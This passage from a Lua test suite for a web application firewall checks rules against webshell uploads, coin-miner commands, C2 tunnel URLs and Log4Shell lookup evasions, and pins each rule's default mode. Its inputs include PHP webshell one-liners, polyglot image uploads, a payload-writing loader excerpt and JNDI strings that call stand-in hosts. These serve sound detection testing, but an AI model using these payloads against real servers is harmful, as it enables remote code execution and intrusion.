  check(hit == true,                                       "48: X1 c2_tunnel — discord hit")
  check(reason == "WAF_C2:TUNNEL:DISCORD_CDN",             "48: X1 c2_tunnel — discord tag")
end

-- ── Test 49: X1 c2_tunnel — bare pastebin.com without /raw/ doesn't fire ─────
do
  disable_all_rules()
  waf.set_rule("rule_c2_tunnel", "logonly")

  -- Pastebin homepage URLs don't have /raw/ — those are usually shared by
  -- humans, not used for C2.
  local hit = waf.check(fresh_ctx({
    args = "ref=https://pastebin.com/AbCdEf12",
  }))
  check(hit == false, "49: X1 c2_tunnel — bare pastebin.com without /raw/, no hit")
end

-- ── Test 50: X2 coinminer — xmrig invocation flag (rule 327) ────────────────
do
  disable_all_rules()
  waf.set_rule("rule_coinminer", "logonly")

  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    method = "POST",
    body   = "cmd=xmrig --url stratum+tcp://pool.example:4444 -u WALLET",
  }))
  check(hit == true,                                          "50: X2 coinminer — hit")
  check(reason and reason:find("COINMINER:XMRIG_URL", 1, true), "50: X2 coinminer — XMRIG_URL tag")
  check(action == "logonly",                                  "50: X2 coinminer — logonly")
  check(rule_id == 327,                                       "50: X2 coinminer — rule id 327")
end

-- ── Test 51: X2 coinminer — public pool hostname only ───────────────────────
do
  disable_all_rules()
  waf.set_rule("rule_coinminer", "logonly")

  local hit, reason = waf.check(fresh_ctx({
    body = "config=pool.minexmr.com:5555",
  }))
  check(hit == true,                                                "51: X2 coinminer — pool hit")
  check(reason and reason:find("COINMINER:POOL_MINEXMR", 1, true),  "51: X2 coinminer — POOL_MINEXMR tag")
end

-- ── Test 54z: ctx.self_origin short-circuits the WAF before any rule runs ──
-- cfm.lua computes self_origin via is_self_origin(ip) and passes it into
-- waf.check(). Even with rules that would otherwise fire on a payload,
-- self-origin must return (false, nil, nil, nil) immediately — defence in
-- depth against any caller that bypasses cfm.lua's Step 0a hard bypass.
do
  disable_all_rules()
  -- Block-class rule that would normally fire on a JNDI payload.
  waf.set_rule("rule_rce", "block")

  local hit, reason, ttl, action = waf.check(fresh_ctx({
    args        = "x=${jndi:ldap://evil/}",
    self_origin = true,
  }))
  check(hit == false,   "54z: self_origin — hit=false despite RCE payload")
  check(reason == nil,  "54z: self_origin — reason nil")
  check(ttl == nil,     "54z: self_origin — ttl nil")
  check(action == nil,  "54z: self_origin — action nil")
end

-- ── Test 54z2: ctx.self_origin=false does not bypass ─────────────────────────
do
  disable_all_rules()
  waf.set_rule("rule_rce", "block")

  local hit, _reason, _ttl, action = waf.check(fresh_ctx({
    args        = "x=${jndi:ldap://evil/}",
    self_origin = false,
  }))
  check(hit == true,        "54z2: self_origin=false — RCE still fires")
  check(action == "block",  "54z2: self_origin=false — action=block")
end

-- Helper to build a multipart body with a single part of the given headers
-- and payload. Boundary is a fixed test sentinel; the same string is fed
-- into the request Content-Type header.
local TEST_BOUNDARY = "----CFMTestBoundary12345"
local function multipart_body(part_headers, payload)
  return "--" .. TEST_BOUNDARY .. "\r\n"
      .. part_headers .. "\r\n\r\n"
      .. payload .. "\r\n"
      .. "--" .. TEST_BOUNDARY .. "--\r\n"
end
local TEST_CT = "multipart/form-data; boundary=" .. TEST_BOUNDARY

-- ── Test 59: W4 polyglot — image/png CT + <?php opener (rule 412) ───────────
do
  disable_all_rules()
  waf.set_rule("rule_polyglot_upload", "logonly")

  local body = multipart_body(
    'Content-Disposition: form-data; name="avatar"; filename="x.png"\r\n'
    .. 'Content-Type: image/png',
    "<?php @eval($_POST['c']); ?>")
  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = TEST_CT },
    body    = body,
  }))
  check(hit == true,                                       "59: W4 polyglot — hit")
  check(reason == "WAF_UPLOAD_CONTENT:POLYGLOT_PHP",       "59: W4 polyglot — POLYGLOT_PHP tag")
  check(action == "logonly",                               "59: W4 polyglot — logonly")
  check(rule_id == 412,                                    "59: W4 polyglot — rule id 412")
end

-- ── Test 60: W4 polyglot — .jpg filename without image CT still fires ───────
do
  disable_all_rules()
  waf.set_rule("rule_polyglot_upload", "logonly")

  -- No Content-Type on the part — but the filename ends in .jpg, which is
  -- enough to trigger the image-claimed branch.
  local body = multipart_body(
    'Content-Disposition: form-data; name="up"; filename="cute.jpg"',
    "GIF89a<?php system($_GET['c']); ?>")
  local hit, reason = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = TEST_CT },
    body    = body,
  }))
  check(hit == true,                                                    "60: W4 polyglot — .jpg name, no CT, hit")
  check(reason == "WAF_UPLOAD_CONTENT:POLYGLOT_PHP",                    "60: W4 polyglot — POLYGLOT_PHP tag")
end

-- ── Test 60b: W4 polyglot — real photos carrying "<%" by chance don't fire ──
-- The first 64 bytes of two real uploads from rigel (2026-11-01): a JPEG whose
-- quantization table holds 0x3C 0x25, and a WebP whose RIFF size does. `<%`
-- is ASP/JSP, which nothing on the fleet executes; ~1 in 1 000 real images
-- carry it, and rule 412 banned customers for their product photos.
do
  disable_all_rules()
  waf.set_rule("rule_polyglot_upload", "logonly")
  local function unhex(h) return (h:gsub("..", function(x) return string.char(tonumber(x, 16)) end)) end
  local samples = {
    { "photo.jpg", "image/jpeg", "ffd8ffe000104a46494600010100000100010000ffdb0084000b0b0b0b0c0b0d0e0e0d12131113121a181616181a271c1e1c1e1c273c252b25252b253c354034" },
    { "photo.webp", "image/webp", "524946463c2501005745425056503820302501001020069d012a000455053ed164a950a82539b8a6356a53301a09676edc82d51efd0703418f23ed5b890abfc5" },
  }
  for _, sm in ipairs(samples) do
    local bytes = unhex(sm[3])
    check(bytes:find("<%", 1, true) ~= nil, "60b: sample " .. sm[1] .. " carries <%")
    local body = multipart_body(
      'Content-Disposition: form-data; name="async-upload"; filename="' .. sm[1] .. '"\r\n'
      .. 'Content-Type: ' .. sm[2],
      bytes .. string.rep("\0", 256))
    local hit, reason = waf.check(fresh_ctx({
      method  = "POST",
      headers = { ["Content-Type"] = TEST_CT },
      body    = body,
    }))
    check(hit == false, "60b: W4 polyglot — real " .. sm[1] .. " with <% by chance, no hit (got " .. tostring(reason) .. ")")
  end
  -- A stray 3C 3F 3D in an image's binary is not a short echo; a real one is.
  local stray = multipart_body(
    'Content-Disposition: form-data; name="up"; filename="x.jpg"\r\nContent-Type: image/jpeg',
    "\255\216\255\224\0\16JFIF\0\1<?=\3\200\255\219\0\132" .. string.rep("\0", 64))
  check(waf.check(fresh_ctx({ method = "POST", headers = { ["Content-Type"] = TEST_CT }, body = stray })) == false,
        "60b: W4 polyglot — stray <?= bytes in a JPEG, no hit")
  local short = multipart_body(
    'Content-Disposition: form-data; name="up"; filename="x.gif"\r\nContent-Type: image/gif',
    "GIF89a<?=`$_GET[c]`?>")
  local _, sreason = waf.check(fresh_ctx({ method = "POST", headers = { ["Content-Type"] = TEST_CT }, body = short }))
  check(sreason == "WAF_UPLOAD_CONTENT:POLYGLOT_PHP_SHORT", "60b: W4 polyglot — GIF89a<?=`$_GET[c]`?> still fires (got " .. tostring(sreason) .. ")")
  -- An ASP/JSP opener at the very start no longer counts either.
  local body = multipart_body(
    'Content-Disposition: form-data; name="up"; filename="x.jpg"',
    "<%@ page import=\"java.util.*\" %>")
  check(waf.check(fresh_ctx({ method = "POST", headers = { ["Content-Type"] = TEST_CT }, body = body })) == false,
        "60b: W4 polyglot — JSP directive no longer counts")
end

-- ── Test 61: W4 polyglot — image part without executable opener doesn't fire ─
do
  disable_all_rules()
  waf.set_rule("rule_polyglot_upload", "logonly")

  -- A real PNG starts with the PNG signature bytes — no <?php / <% / <jsp:.
  local body = multipart_body(
    'Content-Disposition: form-data; name="avatar"; filename="x.png"\r\n'
    .. 'Content-Type: image/png',
    "\x89PNG\r\n\x1a\n....IHDR....actually-an-image")
  local hit = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = TEST_CT },
    body    = body,
  }))
  check(hit == false, "61: W4 polyglot — real PNG bytes, no hit")
end

-- ── Test 62: W4 polyglot — text form field with <?php text doesn't fire ─────
do
  disable_all_rules()
  waf.set_rule("rule_polyglot_upload", "logonly")

  -- A regular text form field (no image CT, no image extension) carrying
  -- <?php text. Rule 402 would scan the raw body and fire; W4 does NOT
  -- because the part isn't image-claimed.
  local body = multipart_body(
    'Content-Disposition: form-data; name="snippet"',
    "<?php echo 'pasted code sample for the article'; ?>")
  local hit = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = TEST_CT },
    body    = body,
  }))
  check(hit == false, "62: W4 polyglot — non-image text field with <?php text, no hit")
end

-- ── Test 63: Rule 404 ext — <?php + $_POST + dynamic include fires (404) ───
do
  disable_all_rules()
  waf.set_rule("rule_php_webshell_body", "challenge")

  -- Loader-pattern fingerprint shared by samples 1+4 (forms.php / user.php)
  -- from the 2026-05-09 sample-replay audit: include's argument is a
  -- variable that came from $_POST. Score: <?php(+2) + $_POST(+2) +
  -- dyn-include(+1) = 5 → fires.
  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = "application/x-www-form-urlencoded" },
    body    = "src=<?php $tmp=$_POST['key']; include $tmp;",
  }))
  check(hit == true,                                          "63: rule 404 ext — hit")
  check(reason == "WAF_PHP_WEBSHELL_BODY:RAW_DYN_INCLUDE",    "63: rule 404 ext — RAW_DYN_INCLUDE tag")
  check(action == "challenge",                                "63: rule 404 ext — challenge action")
  check(rule_id == 404,                                       "63: rule 404 ext — rule id 404 (extension, not new rule)")
end

-- ── Test 64: Rule 404 ext — sanitised forms.php loader (variable include) ──
do
  disable_all_rules()
  waf.set_rule("rule_php_webshell_body", "challenge")

  -- Faithful sanitised excerpt from the 5a71c4ab-forms.php sample:
  -- include_once $_13 (variable form). Score: <?php(+2) + $_POST(+2) +
  -- dyn-include_once(+1) = 5 → fires.
  local body = '<?php if(@$_POST["key"]!==null): '
            .. '$_13="/tmp/.pset"; '
            .. '$f=fopen($_13,"w"); fwrite($f,$payload); fclose($f); '
            .. 'include_once $_13; unlink($_13); '
            .. 'endif;'
  local hit, reason = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = "application/x-www-form-urlencoded" },
    body    = body,
  }))
  check(hit == true,                                                 "64: rule 404 ext — forms.php sample hit")
  check(reason == "WAF_PHP_WEBSHELL_BODY:RAW_DYN_INCLUDE_ONCE",      "64: rule 404 ext — RAW_DYN_INCLUDE_ONCE tag")
end

-- ── Test 65: Rule 404 ext — bare WP bootstrap (literal include, no SG) ─────
do
  disable_all_rules()
  waf.set_rule("rule_php_webshell_body", "challenge")

  -- WordPress-style bootstrap: literal include __DIR__... — has_dynamic_include
  -- skips this (next char after `include\s+` is `_`, not `$`). Score: 2+0=2.
  local hit = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = "application/x-www-form-urlencoded" },
    body    = '<?php include __DIR__."/wp-blog-header.php";',
  }))
  check(hit == false, "65: rule 404 ext — WP bootstrap (literal include), no hit")
end

-- ── Test 66: Rule 404 ext — legit echo with $_POST does NOT fire (FP fix) ──
do
  disable_all_rules()
  waf.set_rule("rule_php_webshell_body", "challenge")

  -- Pre-fix this body scored 5 (<?php + $_POST + ;<?php bonus) and FP'd
  -- with tag RAW_SUPERGLOBAL — the bonus has been removed. New score:
  -- <?php(+2) + $_POST(+2) = 4 < 5 → no hit. This is the targeted FP fix.
  local hit = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = "application/x-www-form-urlencoded" },
    body    = "<?php $x=$_POST['msg']; echo htmlspecialchars($x);",
  }))
  check(hit == false, "66: rule 404 ext — legit echo with $_POST, no FP")
end

-- ── Test 67: Rule 404 ext — legit code-snippet save with literal require ──
do
  disable_all_rules()
  waf.set_rule("rule_php_webshell_body", "challenge")

  -- Code-snippet plugin save: require_once with literal-string path,
  -- alongside a $_POST capture. Pre-fix this scored 5 and FP'd. Now:
  -- has_dynamic_include skips the literal-string require_once, so
  -- score = <?php(+2) + $_POST(+2) = 4 → no hit.
  local hit = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = "application/x-www-form-urlencoded" },
    body    = "<?php require_once 'config.php'; $key=$_POST['k']; save($key);",
  }))
  check(hit == false, "67: rule 404 ext — legit literal-require + $_POST, no FP")
end

-- ── Test 67b: Rule 404 — method / static calls are not the exec builtin ────
-- orion 2026-09-28: saving a PDO class in the cPanel File Manager editor was
-- blocked as RAW_EXEC because `$this->db->exec(` matched the global exec().
do
  local function body404(body)
    disable_all_rules()
    waf.set_rule("rule_php_webshell_body", "challenge")
    return waf.check(fresh_ctx({
      method  = "POST",
      headers = { ["Content-Type"] = "application/x-www-form-urlencoded" },
      body    = body,
    }))
  end
  local urlenc = function(x)
    return (x:gsub("[^%w%-_%.~]", function(c) return string.format("%%%02X", c:byte()) end))
  end

  -- Negatives: method / nullsafe / static calls and declarations.
  check(body404('<?php $this->db->exec("CREATE TABLE t (id INT)");') == false,
        "67b: ->exec( (PDO) is not RAW_EXEC")
  check(body404("file_charset=utf-8&page=" .. urlenc('<?php $this->db->exec("UPDATE t SET x=1");')) == false,
        "67b: url-encoded editor save with ->exec( is not RAW_EXEC")
  check(body404('<?php $db?->exec("x");') == false, "67b: ?->exec( is not RAW_EXEC")
  check(body404('<?php Runner::system("x");') == false, "67b: ::system( is not RAW_SYSTEM")
  check(body404('<?php $this->assert(true);') == false, "67b: ->assert( is not RAW_ASSERT")
  check(body404('<?php class P { public function exec($q) { return 1; } }') == false,
        "67b: function exec( declaration is not RAW_EXEC")
  check(body404('<?php class P { public function &exec($q) { return $q; } }') == false,
        "67b: function &exec( declaration is not RAW_EXEC")
  check(body404('<?php $r = $a[0]->exec("x"); $s = f()->system("y"); ${"o"}->exec("z");') == false,
        "67b: ]-> )-> }-> are method calls")
  -- PSR-12 fluent chain: whitespace / a newline BEFORE the arrow.
  check(body404("<?php\nclass A { function run() { return $this->db\n    ->exec($sql); } }") == false,
        "67b: multi-line fluent chain ->exec( is not RAW_EXEC")
  check(body404("<?php $pdo\n  ?->exec('x'); $q = $b ->exec('y');") == false,
        "67b: spaced / newline before -> and ?-> are method calls")

  -- Positives: the global builtin still fires, even next to a method call.
  local hit, reason = body404('<?php exec("id");')
  check(hit == true and reason == "WAF_PHP_WEBSHELL_BODY:RAW_EXEC", "67b: bare exec( still RAW_EXEC")
  hit, reason = body404('<?php @exec($c);')
  check(hit == true and reason == "WAF_PHP_WEBSHELL_BODY:RAW_EXEC", "67b: @exec( still RAW_EXEC")
  hit, reason = body404('<?php \\exec($c);')
  check(hit == true and reason == "WAF_PHP_WEBSHELL_BODY:RAW_EXEC", "67b: \\exec( still RAW_EXEC")
  hit, reason = body404('<?php $db->exec("x"); exec("id");')
  check(hit == true and reason == "WAF_PHP_WEBSHELL_BODY:RAW_EXEC",
        "67b: a method call earlier does not mask a later global exec(")
  hit, reason = body404('<?php $pdo->exec("x"); system($_GET["c"]);')
  check(hit == true and reason == "WAF_PHP_WEBSHELL_BODY:RAW_SYSTEM_GET",
        "67b: ->exec( plus global system($_GET) still fires")

  -- The exemption is adjacency only: a comment ending in `->` / `::` /
  -- `function` right before a REAL call must not hide it (review finding).
  for _, b in ipairs({
    "<?php //->\nsystem($_GET['c']);",
    "<?php #::\nexec($_POST['c']);",
    "<?php //function\nsystem($_GET['c']);",
    "<?php // $x->\nsystem($_GET['c']);",
    "<?php /* -> */ system($_GET['c']);",
    "<?php $db -> exec ($_GET['c']);",      -- spaced: fails closed
    "<?php $i=0; $i-->system($_GET['c']);", -- `($i--) > system(`: no operand before ->
    "<?php $i-->exec($_POST['c']);",
    "<?php $i?-->system($_GET['c']);",
    "<?php //->system(1);\n system($_GET['c']);",  -- a later real call still scores
  }) do
    check(body404(b) == true, "67b: adjacency-only exemption still fires on " .. b:gsub("\n", "\\n"))
  end
  check(body404("file_charset=utf-8&page=" .. urlenc("<?php //->\nsystem($_GET['c']);")) == true,
        "67b: url-encoded comment steer still fires")

  -- The tag names the call that scored, not a method call with the same name.
  hit, reason = body404('<?php $svc->system($_GET["x"]); exec($c);')
  check(hit == true and reason == "WAF_PHP_WEBSHELL_BODY:RAW_EXEC",
        "67b: ->system( + $_GET does not tag RAW_SYSTEM_GET when only exec( scored")
end

-- ── Test for regression: rule 402 upload_content path doesn't crash ────────
-- Pre-fix: cfm_waf.lua:679 called is_known_legit_php_upload_endpoint as a
-- bare global (the helper is exported on the util module but no local
-- binding existed in cfm_waf.lua). Any multipart POST that triggered the
-- rule_upload_content branch would crash _M.check with
--   "attempt to call global 'is_known_legit_php_upload_endpoint' (a nil value)"
-- Default mode is `block`, so this fired in production on every multipart
-- upload — but no test exercised the path because of the crash.
do
  disable_all_rules()
  waf.set_rule("rule_upload_content", "block")

  -- Multipart body with a PHP-tag opener — would fire rule 402.
  local body = "--b\r\n"
            .. 'Content-Disposition: form-data; name="f"; filename="x.php"\r\n'
            .. "\r\n"
            .. "<?php eval($_POST['c']);\r\n"
            .. "--b--\r\n"

  -- Non-legit URI: rule should fire.
  local hit, reason, _ttl, action, _hits, rule_id = waf.check(fresh_ctx({
    method  = "POST",
    uri     = "/uploads/x.php",
    headers = { ["Content-Type"] = "multipart/form-data; boundary=b" },
    body    = body,
  }))
  check(hit == true,                                              "regression: rule 402 fires on multipart PHP upload")
  check(reason and reason:find("WAF_UPLOAD_CONTENT", 1, true),    "regression: WAF_UPLOAD_CONTENT family")
  check(action == "block",                                        "regression: block action")
  check(rule_id == 402,                                           "regression: rule id 402")

  -- Legit URI (Code Snippets plugin REST endpoint) should be skipped by
  -- is_known_legit_php_upload_endpoint, so the rule does NOT fire.
  local hit2 = waf.check(fresh_ctx({
    method  = "POST",
    uri     = "/wp-json/code-snippets/import",
    headers = { ["Content-Type"] = "multipart/form-data; boundary=b" },
    body    = body,
  }))
  check(hit2 == false, "regression: rule 402 skipped on Code Snippets endpoint (legit upload bypass)")

  -- String Locator plugin (in-browser PHP file editor) save endpoint — the
  -- POST body is the raw theme/plugin file being edited, so it legitimately
  -- carries <?php. is_known_legit_php_upload_endpoint must skip rule 402 here.
  local hit3 = waf.check(fresh_ctx({
    method  = "POST",
    uri     = "/wp-json/string-locator/v1/save",
    headers = { ["Content-Type"] = "multipart/form-data; boundary=b" },
    body    = body,
  }))
  check(hit3 == false, "regression: rule 402 skipped on String Locator save endpoint (legit code-editor bypass)")
end

-- ── Test 68: Rule 404 ext — eval-family still fires (no regression) ────────
do
  disable_all_rules()
  waf.set_rule("rule_php_webshell_body", "challenge")

  -- The original eval-detection path was the rule's main purpose. Removing
  -- the ;<?php bonus mustn't weaken it. Score: <?php(+2) + $_POST(+2) +
  -- eval((+3) = 7 → fires with RAW_EVAL_POST (the specific lookbehind).
  local hit, reason = waf.check(fresh_ctx({
    method  = "POST",
    headers = { ["Content-Type"] = "application/x-www-form-urlencoded" },
    body    = "<?php @eval($_POST['c']);",
  }))
  check(hit == true,                                              "68: rule 404 ext — eval+$_POST still fires")
  check(reason == "WAF_PHP_WEBSHELL_BODY:RAW_EVAL_POST",          "68: rule 404 ext — RAW_EVAL_POST tag preserved")
end

-- ── Test 71: promotion defaults hold in the default CFG ────────────────────
-- Earlier clean burn-ins promoted the original challenge batch; the 2026-08-23
-- batch additionally promotes 101/319/701 to challenge and 309/510/511/512 to
-- block. Read a freshly-required module so earlier set_rule() calls do not
-- pollute the snapshot.
do
  package.loaded["cfm_waf"] = nil
  package.loaded["cfm_waf_detectors"] = nil
  package.loaded["cfm_waf_util"] = nil
  local fresh_waf = require("cfm_waf")
  local snap = fresh_waf.get_config()
  -- Every challenge-tier rule serves the same page, so as of 2026-09-23 the
  -- whole tier is challenge_v2 (the solve is scored for headless evidence at
  -- verify; a real user's solve still passes — absence never convicts). Since
  -- 2026-11-14 NO rule stays at plain "challenge": rule_long_path_segment (102)
  -- was held for a rendering crawler (Googlebot) that v2 would reject, but the
  -- bypass list keeps the Google/Bing crawler ranges out of the WAF entirely
  -- (cfm.lua Step 0, and a lockdown-held crawler skips the inline WAF too), and
  -- a 7-day fleet read found no crawler-range hit on it. A rule added here
  -- needs a reason that still holds.
  -- (rule_bad_ua (201) is NOT held: a JS-capable headless browser hiding behind
  --  an empty/library UA solves a v1 challenge and passes; v2 scores it. A real
  --  user's UA never trips the scored tier, so no FP.)
  local challenge_ok = {}
  for name, mode in pairs(snap) do
    if name:sub(1, 5) == "rule_" and mode == "challenge" then
      check(challenge_ok[name] == true,
            "71: " .. name .. " is at plain 'challenge' — the whole tier is challenge_v2 now; " ..
            "add it to challenge_ok with a reason if that is deliberate")
    end
  end
  -- Spot-check that representative rules did land at challenge_v2 (guards a
  -- snapshot that somehow reports nothing at "challenge" for the wrong reason).
  local must_be_challenge_v2 = {
    "rule_xss", "rule_xss_body", "rule_ip_host",
    "rule_debug_toggles", "rule_header_flood", "rule_ssrf",
    "rule_serialize", "rule_c2_tunnel", "rule_auth_burst",
    "rule_cmd_payload", "rule_bad_ua",
    -- logonly→challenge_v2 2026-12-29.
    "rule_php_numeric_xor_obfuscation", "rule_wc_wishlist_get_crawl",
    -- logonly→challenge_v2 2026-09-23 (PR3): attack-only, a human's solve passes.
    "rule_crlf_injection", "rule_superglobal_override",
    -- challenge→challenge_v2 2026-11-14: the last v1 hold.
    "rule_long_path_segment",
    -- logonly→challenge_v2 2026-12-27.
    "rule_php_char_pool_obfuscation", "rule_php_superglobal_callable", "rule_php_decode_chain",
  }
  for _, name in ipairs(must_be_challenge_v2) do
    check(snap[name] == "challenge_v2",
          "71: " .. name .. " ships as 'challenge_v2' (got " .. tostring(snap[name]) .. ")")
  end
  local must_be_block = {
    "rule_traversal",  -- promoted challenge→block 2026-09-05 (clean 6-server FP review, docs/waf.md)
    "rule_sqli_blind_lexical",
    "rule_xmlrpc_multicall",
    "rule_xmlrpc_pingback",
    "rule_xmlrpc_post_burst",
    "rule_sqli_union_variant",  -- challenge_v2→block 2026-12-01 (sqlmap UNION ALL from the residential-proxy scanner, 0 FP), ban held
    -- →block 2026-12-27, bans held (scanners only, 0 GR/CY)
    "rule_shellshock", "rule_cmd_params", "rule_proxy_header_sqli", "rule_log4shell",
    "rule_cve_magento_cosmicsting",
    -- →block 2026-12-29, bans held (no visitor in the kept logs of 8 nodes)
    "rule_ua_quoted", "rule_sqli_shape", "rule_scanner_ua", "rule_upload_obfuscation",
    "rule_php_webshell_body", "rule_webshell_path", "rule_ctrl_chars",
  }
  for _, name in ipairs(must_be_block) do
    check(snap[name] == "block",
          "71: " .. name .. " ships as 'block' (got " .. tostring(snap[name]) .. ")")
  end
end

-- ── Test 72: rule_log4shell — evasion-variant body hit ──────────────────────
-- The bare "${jndi:" form is caught by rule_rce (320). rule_log4shell (328)
-- covers the lookup-syntax evasion that defeats substring matching on 320.
do
  disable_all_rules()
  waf.set_rule("rule_log4shell", "challenge")

  local body = [[{"x":"${${::-j}${::-n}${::-d}${::-i}:ldap://evil/a}"}]]
  local hit, reason, _ttl, action, _hits, waf_rule_id = waf.check(fresh_ctx({
    method  = "POST",
    body    = body,
    headers = { ["Content-Type"] = "application/json" },
  }))
  check(hit == true,                                          "72: log4shell — hit=true")
  check(reason and reason:find("WAF_CVE:LOG4SHELL", 1, true), "72: log4shell — reason prefix")
  check(action == "challenge",                                "72: log4shell — action=challenge")
  check(waf_rule_id == 328,                                   "72: log4shell — rule_id=328")
end

-- ── Test 73: rule_log4shell — header-borne ${lower:j} evasion ───────────────
do
  disable_all_rules()
  waf.set_rule("rule_log4shell", "challenge")

  local hit, reason, _ttl, _action, _hits, waf_rule_id = waf.check(fresh_ctx({
    headers = { ["User-Agent"] = "${lower:jndi}:ldap://attacker/x" },
  }))
  check(hit == true,                                          "73: log4shell hdr — hit=true")
  check(reason and reason:find("WAF_CVE:LOG4SHELL", 1, true), "73: log4shell hdr — reason prefix")
  check(waf_rule_id == 328,                                   "73: log4shell hdr — rule_id=328")
end

-- ── Test 74: rule_log4shell — clean request must not fire ───────────────────
do
  disable_all_rules()
  waf.set_rule("rule_log4shell", "challenge")

  local hit = waf.check(fresh_ctx({
    method = "POST",
    body   = [[{"price":"$10","template":"$user.name"}]],
    headers = { ["Content-Type"] = "application/json" },
  }))
  check(hit == false, "74: log4shell — clean POST does not fire")
end

-- ── Test 74a: rule_log4shell — every evasion tag fires ──────────────────────
-- One case per evasion family so a regression in any single branch is caught.
do
  disable_all_rules()
  waf.set_rule("rule_log4shell", "challenge")

  local cases = {
    { args = "x=${env:FOO}",                             expect = "ENV"         },
    { args = "x=${sys:user.home}",                       expect = "SYS"         },
    { args = "x=${main:0}",                              expect = "MAIN"        },
    { args = "x=${date:yyyy}",                           expect = "DATE"        },
    { args = "x=${base64:Zm9v}",                         expect = "BASE64"      },
    { args = "x=${upper:J}ndi:ldap://e/a",               expect = "UPPER"       },
    { args = "x=${::-j}ndi:ldap://e/a",                  expect = "DEFAULT_VAL" },
  }
  for _, c in ipairs(cases) do
    local hit, reason, _ttl, _action, _hits, waf_rule_id = waf.check(fresh_ctx({ args = c.args }))
    check(hit == true,
          "74a/" .. c.expect .. ": hit=true (args=" .. c.args .. ")")
    check(reason and reason:find("WAF_CVE:LOG4SHELL:" .. c.expect, 1, true),
          "74a/" .. c.expect .. ": tag present (got " .. tostring(reason) .. ")")
    check(waf_rule_id == 328,
          "74a/" .. c.expect .. ": rule_id=328")
  end
end

-- ── Test 74b: rule_log4shell at challenge_v2 — only the Log4Shell tags bite ─
-- 2026-11-01: 328 ships at challenge_v2, but the template-shaped tags (NESTED,
-- ENV, SYS, MAIN, DATE, BASE64) stay logonly at any mode: WAF_CVE is high-risk
-- and armed, so a cleared customer's challenge-tier hit is a 403 and a ban.
do
  disable_all_rules()
  waf.set_rule("rule_log4shell", "challenge_v2")

  -- The fleet's real hits: JNDI in X-Api-Version / Referer from a scanner.
  local hit, reason, _ttl, action, _hits, rid = waf.check(fresh_ctx({
    headers = { ["x-api-version"] = "${jndi:ldap://1.2.3.4:1389/a}",
                ["user-agent"] = "Mozilla/5.0 (compatible; scanner/1.0)" },
  }))
  check(hit == true and rid == 328,                              "74b: JNDI header — hit 328")
  check(reason == "WAF_CVE:LOG4SHELL:JNDI:HDR:x-api-version",    "74b: JNDI header — tag (got " .. tostring(reason) .. ")")
  check(action == "challenge_v2",                                "74b: JNDI header — challenge_v2 (got " .. tostring(action) .. ")")

  -- The classic nested default-value payload is DEFAULT_VAL, not NESTED, so
  -- it is enforced (in args/body and in a header).
  local _, r1, _, a1 = waf.check(fresh_ctx({ args = "x=${${::-j}${::-n}${::-d}${::-i}:ldap://e/a}" }))
  check(r1 == "WAF_CVE:LOG4SHELL:DEFAULT_VAL",                   "74b: ${${::-j} args — DEFAULT_VAL (got " .. tostring(r1) .. ")")
  check(a1 == "challenge_v2",                                    "74b: ${${::-j} args — challenge_v2 (got " .. tostring(a1) .. ")")
  local _, r2, _, a2 = waf.check(fresh_ctx({ headers = { ["user-agent"] = "${${lower:j}ndi:ldap://e/a}" } }))
  check(r2 == "WAF_CVE:LOG4SHELL:LOWER:HDR:user-agent",          "74b: ${${lower:j} header — LOWER (got " .. tostring(r2) .. ")")
  check(a2 == "challenge_v2",                                    "74b: ${${lower:j} header — challenge_v2 (got " .. tostring(a2) .. ")")
  local _, _, _, a3 = waf.check(fresh_ctx({ args = "x=${upper:J}ndi:ldap://e/a" }))
  check(a3 == "challenge_v2",                                    "74b: UPPER — challenge_v2 (got " .. tostring(a3) .. ")")

  -- Lookups that RESOLVE to a jndi lookup (defaults with any name length,
  -- quoted date literals, case conversions nested inside) are RESOLVED.
  local long = ("a"):rep(200)
  local resolved = {
    { args = "x=${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap://e/a}", want = "WAF_CVE:LOG4SHELL:RESOLVED" },
    { headers = { ["user-agent"] = "${${env:BARFOO:-j}ndi${env:BARFOO:-:}ldap://e/a}" },
      want = "WAF_CVE:LOG4SHELL:RESOLVED:HDR:user-agent" },
    { headers = { ["user-agent"] = "${${env:" .. long .. ":-j}ndi:ldap://e/a}" },
      want = "WAF_CVE:LOG4SHELL:RESOLVED:HDR:user-agent" },
    { headers = { ["x-api-version"] = "${${date:'j'}${date:'n'}${date:'d'}${date:'i'}:ldap://e/a}" },
      want = "WAF_CVE:LOG4SHELL:RESOLVED:HDR:x-api-version" },
    { args = "x=${${sys:x:-j}${sys:x:-n}di:ldap://e/a}",            want = "WAF_CVE:LOG4SHELL:RESOLVED" },
    { args = "x=${${env:a:-${env:b:-j}}ndi:ldap://e/a}",           want = "WAF_CVE:LOG4SHELL:RESOLVED" },
  }
  for i, c in ipairs(resolved) do
    local _, r, _, a = waf.check(fresh_ctx({ args = c.args, headers = c.headers }))
    check(r == c.want and a == "challenge_v2", "74b/resolved " .. i .. ": " .. c.want .. " challenge_v2 (got " .. tostring(r) .. " " .. tostring(a) .. ")")
  end
  -- Template / shell defaults resolve to plain text: not enforced. A glued
  -- default with no outer ${ spells "jndi:" but no lookup: weak too.
  for _, v in ipairs({ "x=${env:HOME:-/root}", "x=echo ${1:-x} done", "x=${sys:p:-8080}",
                       "x=echo ${PREFIX:-/}usr/bin", "x=${env:FOO:-j}ndi:ldap://e/a",
                       "tpl=`${${item}.name}`" }) do
    local _, r, _, a = waf.check(fresh_ctx({ args = v }))
    check(a == nil or a == "logonly", "74b: " .. v .. " — not enforced (got " .. tostring(r) .. " " .. tostring(a) .. ")")
  end
  -- The unwrap is bounded (LOOKUP_PASSES = 8): a `j` 7 defaults deep still
  -- resolves (7 + the jndi pass); one 9 deep runs out of passes with lookups
  -- still nested, which is DEEP (enforced), not a pass.
  local function nest(depth)
    local inner = "j"
